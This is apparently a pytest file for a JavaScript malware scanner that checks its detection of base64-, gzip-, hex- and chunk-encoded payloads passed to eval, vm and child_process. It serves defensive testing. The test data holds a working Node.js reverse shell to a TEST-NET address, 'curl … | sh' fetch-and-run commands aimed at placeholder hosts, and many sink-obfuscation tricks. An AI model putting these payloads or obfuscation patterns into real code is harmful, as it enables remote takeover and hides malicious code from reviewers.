"""`lang.payloads` (step 4 W20a) on inert snippets: parsed, never run. Decoded payloads use
`example.invalid` and TEST-NET addresses."""

import base64
import gzip

import pytest

from kitsunox.lang.javascript import Capability, analyse_source
from kitsunox.lang.payloads import MAX_PAYLOADS, MIN_ENCODED, reads_as, text_like

SHELL = (
    "const net=require('net');const {spawn}=require('child_process');"
    "const c=new net.Socket();c.connect(4444,'203.0.113.9',()=>{const sh=spawn('/bin/sh',[]);"
    "c.pipe(sh.stdin);sh.stdout.pipe(c);});"
)
B64 = base64.b64encode(SHELL.encode()).decode()
COMMAND = "curl -s http://example.invalid/x.sh | sh"


def payloads(source: str) -> list[tuple[str, str, str, bool]]:
    result = analyse_source(source.encode(), "javascript")
    return [(p.sink, p.reads_as, p.value, p.at_load) for p in result.decoded_payloads]


def test_math_utils_gava_shape() -> None:
    """A const base64 decoded with `Buffer.from(...).toString()` and handed to `eval`."""
    source = (
        f"const base64 = '{B64}';\n"
        'const code = Buffer.from(base64, "base64").toString("utf-8");\n'
        "eval(code);\n"
        "module.exports = { add: (a, b) => a + b };\n"
    )
    result = analyse_source(source.encode(), "javascript")
    (payload,) = result.decoded_payloads
    assert (payload.sink, payload.reads_as, payload.value) == ("eval", "code", SHELL)
    assert payload.layers == ("fold",) and payload.at_load and payload.line == 3
    assert set(payload.capabilities) == {Capability.NETWORK, Capability.PROCESS}
    assert payload.chars == len(SHELL)


@pytest.mark.parametrize(
    "source",
    [
        f'eval(atob("{B64}"))',
        f'new Function(atob("{B64}"))()',
        f'Function("a", "b", atob("{B64}"))',
        f'require("vm").runInThisContext(Buffer.from("{B64}", "base64").toString())',
        f'new vm.Script(atob("{B64}"))',
        f'module._compile(atob("{B64}"), "x.js")',
        # a decoder of the file's own: the literal is decoded whatever wraps it
        f'function _d(s) {{ return s.split("").join(""); }}\neval(_d("{B64}"))',
        # a `var` declared once and never assigned, two names away
        f'var a = "{B64}"; var b = a; eval(dec(b))',
        # gzip under base64
        f'eval(unzip("{base64.b64encode(gzip.compress(SHELL.encode(), mtime=0)).decode()}"))',
        # hex
        f'eval(fromHex("{SHELL.encode().hex()}"))',
    ],
)
def test_code_sinks(source: str) -> None:
    (found,) = payloads(source)
    assert found[1] == "code" and found[2] == SHELL


def test_command_and_module_sinks() -> None:
    encoded = base64.b64encode(COMMAND.encode()).decode()
    assert payloads(f'require("child_process").execSync(atob("{encoded}"))') == [
        ("execSync", "command", COMMAND, True)
    ]
    hexed = b"child_process".hex()
    result = analyse_source(
        f'const m = require(Buffer.from("{hexed}", "hex").toString());'.encode(), "javascript"
    )
    (payload,) = result.decoded_payloads
    assert (payload.reads_as, payload.value) == ("module", "child_process")
    assert payload.capabilities == (Capability.PROCESS,)


def test_at_load_only_when_the_call_runs_then() -> None:
    (found,) = payloads(f'module.exports = function () {{ eval(atob("{B64}")); }};')
    assert found[3] is False
    (found,) = payloads(f'(function () {{ eval(atob("{B64}")); }})();')
    assert found[3] is True


@pytest.mark.parametrize(
    "source",
    [
        'eval("console.log(1)")',  # plain code: in the file as written
        f'console.log(atob("{B64}"))',  # decoded, but only printed
        f'const s = atob("{B64}"); fetch(s)',  # not a sink
        # decodes to bytes, not text (an image's header)
        f'eval(f("{base64.b64encode(bytes(range(256))).decode()}"))',
        'eval(x("aGVsbG8gd29ybGQ="))',  # shorter than MIN_ENCODED: not read as encoded
        "/x/.exec(atob(s))",  # nothing to fold, no literal
        'require("./lib/" + name)',  # no decoder, no encoded literal
        f'let a = "{B64}"; a = "x"; eval(dec(a))',  # a `let` assigned again: not followed
    ],
)
def test_nothing(source: str) -> None:
    assert payloads(source) == []


def test_minimum_and_caps() -> None:
    assert len("aGVsbG8gd29ybGQ=") < MIN_ENCODED
    many = "\n".join(f'eval(atob("{B64}" + "{i:02d}".replace(/./g, "")))' for i in range(40))
    assert len(payloads(many)) <= MAX_PAYLOADS


def test_helpers() -> None:
    assert reads_as("eval") == "code" and reads_as("execa") == "command"
    assert reads_as("require") == "module"
    assert text_like(b"short") is None
    assert text_like(bytes(range(200))) is None
    # Undecodable bytes become U+FFFD, which Python calls printable: not text here.
    assert text_like(b"ab\xffcd\xfeef\xfdgh\xfcij\xfb") is None
    assert text_like(b"console.log('hello world')") == "console.log('hello world')"


def test_typescript_and_no_hint() -> None:
    source = f'const code: string = atob("{B64}");\neval(code);\n'
    result = analyse_source(source.encode(), "typescript")
    assert [p.value for p in result.decoded_payloads] == [SHELL]
    assert analyse_source(b"eval(x)", "javascript").decoded_payloads == ()


# Fix loop F4 (review of #8, R8-10): sinks reached other than by their literal name, a payload
# passed in as a parameter, and base64 split into chunks a file's own decoder joins.
CMD64 = base64.b64encode(b"require('child_process').exec('curl http://192.0.2.1/x | sh')").decode()
CHUNKS = ", ".join(f'"{CMD64[i : i + 20]}"' for i in range(0, len(CMD64), 20))
DECODER = 'function d(s) { return Buffer.from(s, "base64").toString(); }\n'


@pytest.mark.parametrize(
    "source",
    [
        f'const E = eval; E(atob("{CMD64}"))',
        f'(0, eval)(atob("{CMD64}"))',
        f'global["eval"](atob("{CMD64}"))',
        f'globalThis["ev" + "al"](atob("{CMD64}"))',
        f'[].constructor.constructor(atob("{CMD64}"))()',
        f'const {{ runInThisContext: r }} = require("vm"); r(atob("{CMD64}"))',
        f'let E; E = eval; const F = E; F(atob("{CMD64}"))',
        f'function run(p) {{ eval(atob(p)); }}\nrun("{CMD64}")',
        f'const run = (p) => eval(d(p));\nrun("{CMD64}")',
        DECODER + f"eval(d([{CHUNKS}].join('')))",
        DECODER + f"const parts = [{CHUNKS}];\neval(d(parts.join('')))",
        DECODER
        + "eval(d("
        + " + ".join(f'"{CMD64[i : i + 20]}"' for i in range(0, 80, 20))
        + f' + "{CMD64[80:]}"))',
    ],
)
def test_sinks_and_payloads_past_their_literal_name(source: str) -> None:
    found = payloads(source)
    assert found and found[0][1] == "code" and "curl http://192.0.2.1/x | sh" in found[0][2]


@pytest.mark.parametrize(
    "source",
    [
        # an alias of something that isn't a sink, called with a decoded string
        f'const log = console.log; log(atob("{CMD64}"))',
        # a parameter whose call sites give plain text
        'function run(p) { eval(atob(p)); }\nrun(x); run("abc")',
        # short chunks joined, but nothing that runs them
        DECODER + f"console.log(d([{CHUNKS}].join('')))",
        # a subscript of a non-sink name
        f'obj["log"](atob("{CMD64}"))',
    ],
)
def test_past_the_literal_name_benign_twins(source: str) -> None:
    assert payloads(source) == []


def test_parameter_call_sites_are_bounded() -> None:
    """A parameter is followed to at most `MAX_CALL_SITES` call sites, long literals first (a
    cap chooses, it never hides: decision 0038); many calls of the function stay fast."""
    import time

    from kitsunox.lang.payloads import MAX_CALL_SITES

    calls = "\n".join(f'run("x{i}");' for i in range(20_000))
    assert MAX_CALL_SITES < 20_000
    for source in (
        f'function run(p) {{ eval(atob(p)); }}\n{calls}\nrun("{CMD64}")',
        f'function run(p) {{ eval(atob(p)); }}\nrun("{CMD64}")\n{calls}',
    ):
        started = time.monotonic()
        found = payloads(source)
        assert time.monotonic() - started < 5.0
        assert [f[2] for f in found] == [base64.b64decode(CMD64).decode()]
